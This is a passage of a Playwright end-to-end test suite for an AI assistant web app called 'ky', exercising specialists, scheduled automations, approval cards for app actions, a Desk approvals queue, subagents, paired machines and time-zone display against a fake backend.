  const id = `web-${crypto.randomUUID().slice(0, 8)}`;
  await panel(page).getByRole("tab", { name: "Soul" }).click();
  await panel(page).getByRole("button", { name: "+ Specialist" }).click();

  const form = page.getByRole("dialog", { name: "New specialist" });
  await form.getByRole("textbox", { name: "Id" }).fill(id);
  await form.getByRole("textbox", { name: "Description" }).fill("Keeps the builds green.");
  await form.getByRole("textbox", { name: "Brief" }).fill("Run the tests first.");
  await form.getByRole("button", { name: "Save" }).click();
  await expect(form).toBeHidden();

  await panel(page).getByRole("button", { name: new RegExp(`^@${id}`) }).click();
  await page.getByRole("dialog", { name: `@${id}` }).getByRole("button", { name: "Brief v1" }).click();
  const sheet = page.getByRole("dialog", { name: `@${id}` });
  await expect(sheet.getByText("Run the tests first.")).toBeVisible();
  await sheet.getByRole("button", { name: `Edit @${id}` }).click();
  await sheet.getByRole("textbox", { name: `@${id}` }).fill("Run the tests twice.");
  await sheet.getByRole("button", { name: "Save" }).click();
  await expect(sheet.getByText("Version 2")).toBeVisible();

  await sheet.getByRole("button", { name: "More" }).click();
  await sheet.getByRole("menuitem", { name: "History and revert" }).click();
  await sheet.getByRole("list", { name: `@${id} versions` }).getByRole("button", { name: "Revert" }).click();
  await expect(sheet.getByText("Run the tests first.")).toBeVisible();
  await expect(sheet.getByText("Version 3")).toBeVisible();
});

test("shows each specialist's bloub in the Soul tab, and New avatar asks ky for another", async ({ page }) => {
  await open(page);
  const id = `web-${crypto.randomUUID().slice(0, 8)}`;
  await panel(page).getByRole("tab", { name: "Soul" }).click();
  await panel(page).getByRole("button", { name: "+ Specialist" }).click();
  const form = page.getByRole("dialog", { name: "New specialist" });
  await form.getByRole("textbox", { name: "Id" }).fill(id);
  await form.getByRole("textbox", { name: "Description" }).fill("Builds, fixes and ships changes.");
  await form.getByRole("textbox", { name: "Brief" }).fill("Ship small changes.");
  await form.getByRole("button", { name: "Save" }).click();
  await expect(form).toBeHidden();

  // Without a saved one, the row shows the bloub rolled from its id.
  const row = panel(page).getByRole("button", { name: new RegExp(`^@${id}`) });
  await expect(row.getByRole("img", { name: `@${id}` })).toBeVisible();

  const bolt = { name: "Bolt", body: { w: 112, h: 104, corner: 32, color: "#ff7a3d" }, eyes: { count: 1, size: 26 }, top: { kind: "antenna", color: "#2b7fff" }, cheeks: false, feet: true };
  await send(page, `tool avatar ${JSON.stringify({ action: "set", for: id, spec: bolt })}`);
  await expect(page.getByText(`Saved as @${id}'s avatar.`)).toBeVisible();
  await expect(row.getByRole("img", { name: `@${id}` }).locator(`[fill="#ff7a3d"]`)).not.toHaveCount(0);
  await page.screenshot({ path: "test-results/web/specialist-avatar.png" });

  await row.click();
  await page.getByRole("dialog", { name: `@${id}` }).getByRole("button", { name: "Brief v1" }).click();
  const sheet = page.getByRole("dialog", { name: `@${id}` });
  await sheet.getByRole("button", { name: "More" }).click();
  await sheet.getByRole("menuitem", { name: "New avatar" }).click();
  await expect(sheet).toBeHidden();
  await expect(chat(page).getByText(new RegExp(`^Design a new avatar for @${id}`)).first()).toBeVisible();
});

// Crons are UTC and rows show them in the browser's time: India's half-hour offset shows the conversion.
test("sits the specialists answering a group chat beside ky in the pill, counts them, and leaves ky alone after", async ({ page }) => {
  await open(page);
  const tag = crypto.randomUUID().slice(0, 6);
  const [a, b, c] = ["a", "b", "c"].map((letter) => `crew${letter}-${tag}`);
  await panel(page).getByRole("tab", { name: "Soul" }).click();

  for (const id of [a, b, c]) {
    await panel(page).getByRole("button", { name: "+ Specialist" }).click();
    const form = page.getByRole("dialog", { name: "New specialist" });
    await form.getByRole("textbox", { name: "Id" }).fill(id!);
    await form.getByRole("textbox", { name: "Description" }).fill("Helps with sandwiches.");
    await form.getByRole("textbox", { name: "Brief" }).fill("Answer briefly.");
    await form.getByRole("button", { name: "Save" }).click();
    await expect(form).toBeHidden();
  }

  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  await page.getByRole("button", { name: "Add specialists to this chat" }).click();

  for (const id of [a, b, c]) await page.getByRole("menuitemcheckbox", { name: new RegExp(`^@${id}`) }).click();

  await page.keyboard.press("Escape");
  await expect(page.getByRole("button", { name: /^Group chat with/ })).toBeVisible();

  const pill = page.getByRole("button", { name: /^ky: Connected/ });
  await send(page, `@${a} @${b}\n${a}> gate\n${b}> on it`);
  await expect(pill).toHaveAccessibleName(new RegExp(`@${a} answering`));
  await expect(pill.getByText("1/3")).toBeVisible();
  await page.screenshot({ path: "test-results/web/crew-working.png", clip: (await pill.boundingBox())! });
  await page.screenshot({ path: "test-results/web/crew-working-full.png" });

  await release(page);
  await expect(pill).not.toHaveAccessibleName(/answering/);
  await expect(pill.getByText("/3")).toBeHidden();
  await page.waitForTimeout(3_000);
  await page.screenshot({ path: "test-results/web/crew-after.png", clip: (await pill.boundingBox())! });
});

test.describe("automations in Activity", () => {
  test.use({ timezoneId: "Asia/Kolkata", locale: "en-US" });

  /** Activity's sheet of every routine, opened from Today's header. */
  async function routines(page: Page) {
    await openRoutines(page);

    return panel(page).getByRole("region", { name: "Routines" });
  }

  test("pauses, resumes and archives an automation from Activity", async ({ page }) => {
    await open(page);
    const title = `Check the news ${crypto.randomUUID().slice(0, 8)}`;
    const create = { action: "create", title, prompt: "Read the news and sum it up.", cron: "0 9 * * 1-5" };
    await send(page, `tool automation ${JSON.stringify(create)}`);
    await expect(page.getByText(`"${title}" (cron 0 9 * * 1-5`)).toBeVisible();

    // A cron is wall-clock time in the routine's zone: 9 means 9.
    const sheet = await routines(page);
    const automation = sheet.getByRole("listitem", { name: title });
    await expect(automation).toContainText("Weekdays · 9:00 AM");
    await expect(automation).toContainText(/Next run in /);

    if (SHOTS) await page.screenshot({ path: `${SHOTS}/routines-sheet.png` });

    await automation.getByRole("switch", { name: "Pause" }).click();
    await expect(automation).toContainText("Paused");

    await automation.getByRole("switch", { name: "Resume" }).click();
    await expect(automation).toContainText(/Next run in /);
    await expect(automation.getByRole("switch", { name: "Pause" })).toBeVisible();

    const edit = await editIn(automation, title);
    await expect(edit).toContainText("Weekdays · 9:00 AM");
    await expect(edit).toContainText(/Next: /);

    if (SHOTS) await page.screenshot({ path: `${SHOTS}/routine-form.png` });

    await edit.getByRole("button", { name: "More actions" }).click();
    await edit.getByRole("button", { name: "Archive" }).click();
    await expect(automation).toBeHidden();
  });

  /** The routine list in both places: Activity's sheet, and the Routines page beside it. */
  async function bothLists(page: Page) {
    const sheet = await routines(page);
    await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "Routines" }).click();
    const main = page.locator(".stage").and(page.getByRole("region", { name: "Routines" }));
    await expect(main.getByRole("heading", { name: "Routines", level: 1 })).toBeVisible();

    return { sheet, main };
  }

  /** A routine's edit form in its row, opening the row first if it is closed. */
  async function editIn(row: Locator, title: string) {
    const opener = row.getByRole("button", { name: title, exact: true });

    if ((await opener.getAttribute("aria-expanded")) === "false") await opener.click();
    await row.getByRole("button", { name: "Edit", exact: true }).click();

    return row.getByRole("form", { name: "Edit automation" });
  }

  test("Activity's list opens a routine in place for its runs, and stops one", async ({ page }) => {
    await open(page);
    const title = `Triage ${crypto.randomUUID().slice(0, 8)}`;
    // The run waits on the test's gate, so it is still going when Stop is pressed.
    await send(page, `tool automation ${JSON.stringify({ action: "create", title, prompt: "gate", cron: "0 9 1 1 *", createdBy: "user" })}`);
    await expect(page.getByText(`"${title}" (cron`)).toBeVisible();

    const row = (await routines(page)).getByRole("listitem", { name: title });
    await row.getByRole("button", { name: title, exact: true }).click();
    await row.getByRole("button", { name: "Run now" }).click();
    await row.getByRole("button", { name: "Stop" }).click();
    await expect(row.getByRole("region", { name: "Latest run" })).toContainText("Stopped");
    await expect(row.getByRole("listbox", { name: "Recent runs" }).getByRole("option")).toHaveCount(1);
    await release(page);
  });

  test("Cancel and Escape leave a routine's edit, not the list, and keep it as it was", async ({ page }) => {
    await open(page);
    const title = `Water ${crypto.randomUUID().slice(0, 8)}`;
    await send(page, `tool automation ${JSON.stringify({ action: "create", title, prompt: "water them", cron: "0 9 1 1 *", createdBy: "user" })}`);
    await expect(page.getByText(`"${title}" (cron`)).toBeVisible();
    const { sheet, main } = await bothLists(page);

    for (const list of [main, sheet]) {
      const row = list.getByRole("listitem", { name: title });

      for (const leave of ["Cancel", "Escape"]) {
        const form = await editIn(row, title);
        await form.getByLabel("Title").fill("Never saved");

        if (leave === "Cancel") await form.getByRole("button", { name: "Cancel" }).click();
        else await page.keyboard.press("Escape");
        await expect(form).toBeHidden();
        await expect(row.getByRole("button", { name: title, exact: true })).toBeVisible();
      }
    }
  });

  test("an unsaved routine edit survives opening another row, and a save keeps what changed elsewhere meanwhile", async ({ page }) => {
    await open(page);
    const tag = crypto.randomUUID().slice(0, 8);
    const [title, neighbour] = [`Ferns ${tag}`, `Cacti ${tag}`];

    for (const each of [title, neighbour]) {
      await send(page, `tool automation ${JSON.stringify({ action: "create", title: each, prompt: "water them", cron: "0 9 1 1 *", createdBy: "user" })}`);
      await expect(page.getByText(`"${each}" (cron`)).toBeVisible();
    }

    const id = /Created automation (\w+),/.exec((await chat(page).getByText(new RegExp(`Created automation \\w+, "${title}"`)).textContent()) ?? "")?.[1] ?? "";
    const { sheet } = await bothLists(page);
    const row = sheet.getByRole("listitem", { name: title });
    const form = await editIn(row, title);
    await form.getByLabel("Title").fill(`Ferns daily ${tag}`);

    // Another row opens, then this one again: the words typed are still there.
    await sheet.getByRole("listitem", { name: neighbour }).getByRole("button", { name: neighbour, exact: true }).click();
    await expect(form).toBeHidden();
    await row.getByRole("button", { name: title, exact: true }).click();
    await expect(form.getByLabel("Title")).toHaveValue(`Ferns daily ${tag}`);

    // ky changes the prompt while the form is open; saving the title leaves that alone.
    const other = await page.context().newPage();
    await open(other);
    await send(other, `tool automation ${JSON.stringify({ action: "update", id, prompt: "mist them" })}`);
    await expect(chat(other).getByText(/tool said: Updated/).last()).toBeVisible();
    await other.close();
    await form.getByRole("button", { name: "Save" }).click();
    const saved = sheet.getByRole("listitem", { name: `Ferns daily ${tag}` });
    await expect(saved.getByRole("button", { name: "Edit", exact: true })).toBeFocused();
    await expect(saved).toContainText("mist them");
  });

  test("keeps the check-ins switch and archived routines on both lists", async ({ page }) => {
    await open(page);
    const title = `Old letter ${crypto.randomUUID().slice(0, 8)}`;
    await send(page, `tool automation ${JSON.stringify({ action: "create", title, prompt: "write it", cron: "0 9 1 1 *", createdBy: "user" })}`);
    await expect(page.getByText(`"${title}" (cron`)).toBeVisible();
    const { sheet, main } = await bothLists(page);

    for (const list of [main, sheet]) {
      await list.getByRole("button", { name: "Check-ins on" }).click();
      await list.getByRole("button", { name: "Check-ins off" }).click();
      await expect(list.getByRole("button", { name: "Check-ins on" })).toHaveAttribute("aria-pressed", "true");

      const form = await editIn(list.getByRole("listitem", { name: title }), title);
      await form.getByRole("button", { name: "More actions" }).click();
      await form.getByRole("button", { name: "Archive" }).click();
      await list.getByRole("button", { name: /^Archived · \d+/ }).click();
      const archived = list.getByRole("list", { name: "Archived automations" }).getByRole("listitem", { name: title });
      await archived.getByRole("button", { name: "Unarchive" }).click();
      await expect(archived).toBeHidden();
      await expect(list.getByRole("listitem", { name: title })).toContainText("Paused");
    }
  });

  test("adds, edits, runs and deletes an automation from Activity", async ({ page }) => {
    await open(page);
    const title = `Water the plants ${crypto.randomUUID().slice(0, 8)}`;
    const sheet = await routines(page);

    await sheet.getByRole("button", { name: "New", exact: true }).click();
    const form = panel(page).getByRole("form", { name: "New automation" });
    await form.getByLabel("Title").fill(title);
    await form.getByLabel("Prompt").fill("say the plants are watered");
    await form.getByRole("radio", { name: "Cron" }).click();
    await form.getByLabel("Cron").fill("nope");
    await form.getByRole("button", { name: "Save" }).click();
    await expect(form.getByRole("alert")).toContainText('Cannot schedule "nope"');

    await form.getByLabel("Cron").fill("30 7 * * *");
    await expect(form).toContainText("Daily · 7:30 AM");
    await form.getByRole("button", { name: "Save" }).click();
    const automation = sheet.getByRole("listitem", { name: title });
    await expect(automation).toContainText("Daily · 7:30 AM");

    // The chips write the same local cron: Weekly on Monday at 8:00 AM.
    const edit = await editIn(automation, title);
    await expect(edit.getByLabel("Title")).toHaveValue(title);
    await expect(edit.getByRole("radio", { name: "Daily" })).toHaveAttribute("aria-checked", "true");
    await edit.getByRole("radio", { name: "Weekly" }).click();

    for (const day of ["Monday", "Tuesday", "Wednesday", "Thursday", "Friday", "Saturday", "Sunday"]) {
      const toggle = edit.getByRole("button", { name: day, exact: true });
      const pressed = (await toggle.getAttribute("aria-pressed")) === "true";

      if (pressed !== (day === "Monday")) await toggle.click();
    }

    await expect(edit.getByRole("button", { name: "Monday" })).toHaveAttribute("aria-pressed", "true");
    await edit.getByLabel("At", { exact: true }).fill("08:00");
    await expect(edit).toContainText("Mondays · 8:00 AM");
    await edit.getByRole("button", { name: "Save" }).click();
    await expect(automation).toContainText("Mondays · 8:00 AM");

    await automation.getByRole("button", { name: "Run now" }).click();
    await expect(automation).toContainText(/Last run today|Running/);

    await editIn(automation, title);
    await edit.getByRole("button", { name: "More actions" }).click();
    await edit.getByRole("button", { name: "Delete" }).click();
    await edit.getByRole("button", { name: "Delete for good" }).click();
    await expect(sheet.getByRole("listitem", { name: title })).toBeHidden();
  });

  test("pins an automation on a machine to its agent and the agent's model: the row says where, and the form opens on them again", async ({ page }) => {
    await open(page);
    const title = `Tidy the inbox ${crypto.randomUUID().slice(0, 8)}`;
    const sheet = await routines(page);

    await sheet.getByRole("button", { name: "New", exact: true }).click();
    const form = panel(page).getByRole("form", { name: "New automation" });
    await form.getByLabel("Title").fill(title);
    await form.getByLabel("Prompt").fill("archive what's read");
    await form.getByLabel("Runs on").selectOption("webmac");
    await form.getByLabel("Agent").selectOption({ label: "Claude Code" });
    await form.getByRole("button", { name: /More/ }).click();
    await form.getByLabel("Model").selectOption("claude/opus");
    await form.getByLabel("Effort").selectOption("high");

    if (SHOTS) await form.screenshot({ path: `${SHOTS}/routine-agent-model.png` });

    await form.getByRole("button", { name: "Save" }).click();
    await expect(sheet.getByRole("listitem", { name: title })).toBeVisible();

    // The Routines page names where it runs and as what, on the open row.
    await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "Routines" }).click();
    const page_ = page.getByRole("region", { name: "Routines" }).filter({ has: page.getByRole("heading", { name: "Routines", level: 1 }) });
    const row = page_.getByRole("listitem", { name: title });
    await row.getByRole("button", { name: title, exact: true }).click();
    await expect(row).toContainText("webmac · Claude Code · opus high");
    await expect(row).not.toContainText("Won't run as set");

    if (SHOTS) await row.screenshot({ path: `${SHOTS}/routine-agent-row.png` });

    const automation = sheet.getByRole("listitem", { name: title });
    const edit = await editIn(automation, title);
    await expect(edit.getByLabel("Agent")).toHaveValue("claude");
    await expect(edit.getByLabel("Model")).toHaveValue("claude/opus");
    await expect(edit.getByLabel("Effort")).toHaveValue("high");

    // Back to the cloud: the agent's model goes with the agent, and the cloud's picks come back.
    await edit.getByLabel("Runs on").selectOption("");
    await expect(edit.getByLabel("Agent")).toBeHidden();
    await expect(edit.getByLabel("Model")).toHaveValue("");
    await edit.getByRole("button", { name: "Save" }).click();
    await expect(automation).not.toContainText("webmac");

    await editIn(automation, title);
    await edit.getByRole("button", { name: "More actions" }).click();
    await edit.getByRole("button", { name: "Delete" }).click();
    await edit.getByRole("button", { name: "Delete for good" }).click();
    await expect(sheet.getByRole("listitem", { name: title })).toBeHidden();
  });

  test("gives an automation to a specialist with Owner: it saves as that specialist's and opens on it again", async ({ page }) => {
    await open(page);
    const id = `own-${crypto.randomUUID().slice(0, 8)}`;
    await panel(page).getByRole("tab", { name: "Soul" }).click();
    await panel(page).getByRole("button", { name: "+ Specialist" }).click();
    const made = page.getByRole("dialog", { name: "New specialist" });
    await made.getByRole("textbox", { name: "Id" }).fill(id);
    await made.getByRole("textbox", { name: "Description" }).fill("Watches the money.");
    await made.getByRole("textbox", { name: "Brief" }).fill("Be careful.");
    await made.getByRole("button", { name: "Save" }).click();
    await expect(made).toBeHidden();

    const title = `Budget ${crypto.randomUUID().slice(0, 8)}`;
    const sheet = await routines(page);
    await sheet.getByRole("button", { name: "New", exact: true }).click();
    const form = panel(page).getByRole("form", { name: "New automation" });
    await form.getByLabel("Title").fill(title);
    await form.getByLabel("Prompt").fill("check the budget");
    await expect(form.getByLabel("Owner")).toHaveValue("ky");
    await form.getByLabel("Owner").selectOption(id);
    await page.screenshot({ path: "test-results/web/automation-owner.png" });
    await form.getByRole("button", { name: "Save" }).click();
    const automation = sheet.getByRole("listitem", { name: title });
    await expect(automation).toBeVisible();

    const edit = await editIn(automation, title);
    await expect(edit.getByLabel("Owner")).toHaveValue(id);
  });

  test("opens a specialist's page from the Soul tab: its workflows with Pause and Resume, and Ask sends @id to the chat", async ({ page }) => {
    await open(page);
    const id = `pg-${crypto.randomUUID().slice(0, 8)}`;
    await panel(page).getByRole("tab", { name: "Soul" }).click();
    await panel(page).getByRole("button", { name: "+ Specialist" }).click();
    const made = page.getByRole("dialog", { name: "New specialist" });
    await made.getByRole("textbox", { name: "Id" }).fill(id);
    await made.getByRole("textbox", { name: "Description" }).fill("Closes the books.");
    await made.getByRole("textbox", { name: "Brief" }).fill("Be exact.");
    await made.getByRole("button", { name: "Save" }).click();
    await expect(made).toBeHidden();
    const title = `Close ${crypto.randomUUID().slice(0, 8)}`;
    await send(page, `tool automation ${JSON.stringify({ action: "create", title, prompt: "close the month", cron: "0 9 1 * *", owner: id })}`);

    await panel(page).getByRole("tab", { name: "Soul" }).click();
    await panel(page).getByRole("button", { name: new RegExp(`^@${id}`) }).click();
    const sheet = page.getByRole("dialog", { name: `@${id}'s page` });
    const workflows = sheet.getByRole("region", { name: "Workflows" });
    await expect(workflows.getByText(title)).toBeVisible();
    await sheet.screenshot({ path: "test-results/web/specialist-page.png", animations: "disabled" });
    await workflows.getByRole("button", { name: "Pause" }).click();
    await expect(workflows.getByText("paused")).toBeVisible();
    await expect(workflows.getByRole("button", { name: "Run now" })).toBeHidden();
    await workflows.getByRole("button", { name: "Resume" }).click();
    await expect(workflows.getByText("active")).toBeVisible();

    await sheet.getByRole("textbox", { name: `Ask @${id}` }).fill("what's left this month?");
    await sheet.getByRole("button", { name: "Ask" }).click();
    await expect(sheet).toBeHidden();
    await expect(chat(page).getByText(`@${id} what's left this month?`).first()).toBeVisible();
  });

  test("gates an automation on an Executor program: the chat sees its test, Activity its last check, and edits keep it", async ({ page }) => {
    await open(page);
    await connectExecutor(page);
    const title = `School mail ${crypto.randomUUID().slice(0, 8)}`;
    const create = { action: "create", title, prompt: "tell me what school sent", cron: "*/15 * * * *", gate: "answer null" };
    await send(page, `tool automation ${JSON.stringify(create)}`);
    await expect(page.getByText("Gate test: returned nothing (null), so a fire now would be skipped.")).toBeVisible();

    const sheet = await routines(page);
    const automation = sheet.getByRole("listitem", { name: title });
    await expect(automation).toContainText("Every 15 min");

    // An edit that leaves the gate alone keeps it.
    const edit = await editIn(automation, title);
        await expect(edit.getByLabel("Gate")).toHaveValue("answer null");
    await edit.getByLabel("Prompt").fill("tell me what school sent, in one line");
    await edit.getByRole("button", { name: "Save" }).click();
    await expect(automation).toContainText("gated");
    await editIn(automation, title);
    await expect(edit.getByLabel("Gate")).toHaveValue("answer null");

    await edit.getByLabel("Gate").fill('answer ["Trip form due Friday"]');
    await edit.getByRole("button", { name: "Save" }).click();
    await automation.getByRole("button", { name: "Run now" }).click();
    await expect(automation.getByText("gate: found")).toHaveAttribute("title", 'found: ["Trip form due Friday"]');
    await expect(automation).toContainText(/Last run today|Running/);

    // Clearing the field clears the gate.
    await editIn(automation, title);
    await edit.getByLabel("Gate").fill("");
    await edit.getByRole("button", { name: "Save" }).click();
    await expect(edit).toBeHidden();
    await expect(automation.getByText(/^gate/)).toHaveCount(0);
    await editIn(automation, title);
    await edit.getByRole("button", { name: /^More Model/ }).click();
    await expect(edit.getByLabel("Gate")).toHaveValue("");

    await edit.getByRole("button", { name: "More actions" }).click();
    await edit.getByRole("button", { name: "Delete" }).click();
    await edit.getByRole("button", { name: "Delete for good" }).click();
    await expect(automation).toBeHidden();
  });

  test("says a routine's next run, which opens Routines, and keeps each run under Earlier, which opens it", async ({ page }) => {
    await open(page);
    const title = `Stretch ${crypto.randomUUID().slice(0, 8)}`;
    await send(page, `tool automation ${JSON.stringify({ action: "create", title, prompt: "remind me to stretch", cron: "*/30 * * * *" })}`);
    await expect(chat(page).locator(".turn-event", { hasText: title })).toContainText("Created routine");
    const id = /Created automation (\w+),/.exec((await chat(page).getByText(/tool said: Created automation/).last().textContent()) ?? "")?.[1] ?? "";

    await openRoutines(page);

    if (SHOTS) await page.screenshot({ path: `${SHOTS}/activity-routines.png` });
    await expect(panel(page).getByRole("region", { name: "Routines" }).getByText(title)).toBeVisible();
    await panel(page).getByRole("button", { name: "Today", exact: true }).click();

    // A run is one of the day's tasks, under the routine's name and never its id.
    await send(page, `tool automation ${JSON.stringify({ action: "run", id })}`);
    const fired = (await openEarlier(page)).getByRole("button", { name: new RegExp(`^${title} \\d`) });
    await expect(fired).toHaveCount(1, { timeout: 30_000 });
    await expect(panel(page).getByText(/automation-[0-9a-f]/)).toHaveCount(0);

    if (SHOTS) await page.screenshot({ path: `${SHOTS}/activity-fired.png` });

    // The run opens in Activity's place, and Earlier brings back the day, still open.
    await fired.click();
    const run = panel(page).getByRole("region", { name: new RegExp(title) });
    await expect(run).toBeVisible();
    await expect(fired).toBeHidden();
    await run.getByRole("button", { name: "Earlier" }).click();
    await expect(fired).toBeVisible();

    await send(page, `tool automation ${JSON.stringify({ action: "delete", id })}`);
  });
});

test("an app action waits for the user's tap on its card: Approve finishes the program, and Settings sets the tool to Allow, Ask or Block", async ({ page }) => {
  await open(page);
  await connectExecutor(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);

  await send(page, `tool executor_execute ${JSON.stringify({ code: "approve gmail.send send mail to sam" })}`);
  const card = chat(page).getByRole("region", { name: "Approve this app action?" });
  await expect(card.getByText("send mail to sam")).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/approval-card.png` });
  await card.getByRole("button", { name: "Approve" }).click();

  // ky resumes the program at Executor itself, the card goes, and the chat hears what came of it.
  await expect(card).toBeHidden();
  await expect(chat(page).getByText(/did send mail to sam/).first()).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/approval-done.png` });
  await settings(page, "Tools");
  const policy = panel(page).getByRole("radiogroup", { name: "Approvals for gmail.send" });
  await policy.getByRole("radio", { name: "Block" }).click();
  await expect(policy.getByRole("radio", { name: "Block" })).toHaveAttribute("aria-checked", "true");

  if (SHOTS) await panel(page).getByRole("region", { name: "Approvals" }).screenshot({ path: `${SHOTS}/approval-policies.png` });
  // The stack is shared: put the tool back to the default.
  await policy.getByRole("radio", { name: "Ask" }).click();
  await expect(policy.getByRole("radio", { name: "Ask" })).toHaveAttribute("aria-checked", "true");
});

test("the Desk answers every chat's approvals one card at a time, Y, N and L by keyboard, counts them in the sidebar, and ends all clear", async ({ page }) => {
  await open(page);
  await connectExecutor(page);
  const nav = page.getByRole("navigation", { name: "Chats" });
  const entry = nav.getByRole("button", { name: /^Desk/ });
  const desk = page.getByRole("region", { name: "Desk", exact: true });
  const top = desk.locator(".desk-count");
  // "All done" counts the briefs handled today, which earlier tests may have left.
  const allClear = /^(Nothing needs you|All done)/;

  // Clear what earlier tests left waiting, so the counts below are this test's own.
  const clear = async (key: string) => {
    await entry.click();
    await expect(page).toHaveURL(/\?desk/);

    const done = desk.getByRole("region", { name: "Briefs" }).getByRole("button", { name: "Done", exact: true });

    while (!allClear.test((await top.textContent()) ?? "")) {
      const briefs = await done.count();

      if (briefs === 0) await page.keyboard.press(key);
      else {
        await done.first().click();
        await expect(done).toHaveCount(briefs - 1);
      }
    }

    await expect(entry.locator(".desk-badge")).toHaveCount(0);
  };

  await clear("n");

  // One approval in each of three side chats.
  for (const to of ["ana", "bo", "cy"]) {
    const before = page.url();
    await nav.getByRole("button", { name: "New side chat" }).click();
    await expect(page).not.toHaveURL(before);
    await expect(page).toHaveURL(/\?session=/);
    await send(page, `tool executor_execute ${JSON.stringify({ code: `approve gmail.send send mail to ${to}` })}`);
    await expect(chat(page).getByRole("region", { name: "Approve this app action?" })).toBeVisible();
  }

  await expect(entry.locator(".desk-badge")).toHaveText("3");
  await entry.click();
  await expect(top).toHaveText(/^Three things need you/);
  await expect(desk.getByText("1 of 3")).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/desk-page.png` });

  // Each key answers the top card at once and the next takes its place.
  await page.keyboard.press("y");
  await expect(top).toHaveText(/^Two things need you/);
  await expect(entry.locator(".desk-badge")).toHaveText("2", { timeout: 30_000 });
  await page.keyboard.press("n");
  await expect(top).toHaveText(/^One thing needs you/);
  await page.keyboard.press("l");
  await expect(top).toHaveText(allClear);
  await expect(entry.locator(".desk-badge")).toHaveCount(0);

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/desk-clear.png` });

  // Later lasts only this tab: after a reload it waits again, and declining it leaves nothing.
  await page.reload();
  // The Desk page has no topbar to say Connected; the badge comes with the approvals once it is.
  await expect(entry.locator(".desk-badge")).toHaveText("1");
  await clear("n");
});

test("lists the tools ky can use", async ({ page }) => {
  await open(page);
  await connectExecutor(page);
  await panel(page).getByRole("button", { name: /What ky can use/ }).click();
  await expect(panel(page).getByText("machine", { exact: true })).toBeVisible();
  await expect(panel(page).getByText("executor_skills", { exact: true })).toBeVisible();
});

test("shows a subagent's work in Activity and opens its chat", async ({ page }) => {
  await open(page);
  await send(page, "spawn browserhelper say hi from the subagent");
  const task = (await openEarlier(page)).getByRole("button", { name: /say hi from the subagent/ }).first();
  await expect(task).toBeVisible();

  // The task opens in Activity's place, with its steps; its chat opens from there.
  await task.click();
  await expect(panel(page).locator(".task-page-sub")).toContainText("browserhelper");
  await panel(page).getByRole("button", { name: "Open chat" }).click();
  await expect(page.getByRole("button", { name: "Back to the main chat" })).toBeVisible();
  // In the chat: Activity's summary of the task says the same once it ends.
  await expect(chat(page).getByText("echo: say hi from the subagent")).toBeVisible();
  await page.getByRole("button", { name: "Back to the main chat" }).click();
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();
  // Its report to ky stays a line, though it's the newest: ky's own reply says what matters.
  const report = chat(page).locator(".report-line").last();
  await expect(report).toContainText("subagent browserhelper");
  await expect(report).toHaveAttribute("aria-expanded", "false");
  await report.click();
  await expect(chat(page).locator(".report-body").last()).toBeVisible();
});

test("runs a task on a machine and shows its report", async ({ page }) => {
  await open(page);
  await settings(page, "Machines", "webmac");
  await expect(panel(page).locator(".page-head")).toContainText(/idle|task/);
  await send(page, "machine@webmac build the web site");
  await expect(page.getByText("fake claude did: build the web site").first()).toBeVisible();
  await expect(page.getByText("Report from").first()).toBeVisible();
  // The newest report reads open; a second one closes the first to a line.
  const reports = chat(page).locator(".report-line");
  await expect(reports.last()).toHaveAttribute("aria-expanded", "true");
  await send(page, "machine@webmac write the tests");
  await expect(reports).toHaveCount(2);
  await expect(reports.last()).toHaveAttribute("aria-expanded", "true");
  await expect(reports.first()).toHaveAttribute("aria-expanded", "false");
  await expect(chat(page).locator(".report-body").last()).toBeVisible();
  await page.screenshot({ path: SHOTS ? `${SHOTS}/report-open.png` : undefined });
});

test("lists the cloud machine first in Settings, asleep while it has no task", async ({ page }) => {
  await open(page);
  await settings(page, "Machines");
  const machines = panel(page).locator("#settings-machines").getByRole("listitem");
  await expect(machines.first()).toContainText("cloud");
  await expect(machines.first()).toContainText("Asleep");
  await expect(machines.filter({ hasText: "webmac" })).toContainText("Online");
  await machines.first().getByRole("button").click();
  await expect(panel(page).locator(".page-head")).toContainText("Asleep · wakes when it's sent a task");
  await expect(panel(page).getByRole("button", { name: "Unpair this computer" })).toHaveCount(0);
});

test("pauses a machine and notes what it is for in Settings, and the agent is refused it", async ({ page }) => {
  await open(page);
  await settings(page, "Machines");
  // A machine's settings are on its own page.
  const row = panel(page).getByRole("button", { name: /^webmac/ });
  const states = panel(page).getByRole("radiogroup", { name: "Let ky use webmac" });
  await expect(row).toContainText(process.platform === "darwin" ? "macOS" : "Linux");
  await row.click();
  await expect(panel(page).getByRole("heading", { name: "webmac" })).toBeFocused();

  await states.getByRole("radio", { name: "Paused" }).click();
  await expect(states.getByRole("radio", { name: "Paused" })).toHaveAttribute("aria-checked", "true");

  try {
    const note = panel(page).getByRole("textbox", { name: "What it's for (optional)" });
    await expect(panel(page).locator(".page-head")).toContainText("Paused");
    await note.fill("web builds");
    await note.press("Enter");

    await send(page, "machine@webmac build while paused");
    await expect(page.getByText(/webmac is paused/).first()).toBeVisible();

    await page.reload();
    await settings(page, "Machines", "webmac");
    await expect(states.getByRole("radio", { name: "Paused" })).toHaveAttribute("aria-checked", "true");
    await expect(note).toHaveValue("web builds");
  } finally {
    // The other tests use webmac.
    await states.getByRole("radio", { name: "On" }).click();
    await expect(states.getByRole("radio", { name: "On" })).toHaveAttribute("aria-checked", "true");
  }
});

test("shows every time in ky's zone, not the browser's, from the moment it is chosen", async ({ page }) => {
  await open(page);
  // UTC+14: no other zone on this computer reads the same.
  const far = "Pacific/Kiritimati";
  const expiresAt = Date.now() + 5 * 60_000;
  const code = `ZONE-${Date.now()}`;
  const there = new Intl.DateTimeFormat("en-US", { timeZone: far, hour: "numeric", minute: "2-digit" }).format(expiresAt);
  await page.route("**/api/runners/codes", (route) => route.fulfill({ json: { code, expiresAt } }));
  await settings(page, "Proactivity");
  const zone = panel(page).getByRole("combobox", { name: "Time zone" });

  try {
    await zone.selectOption(far);
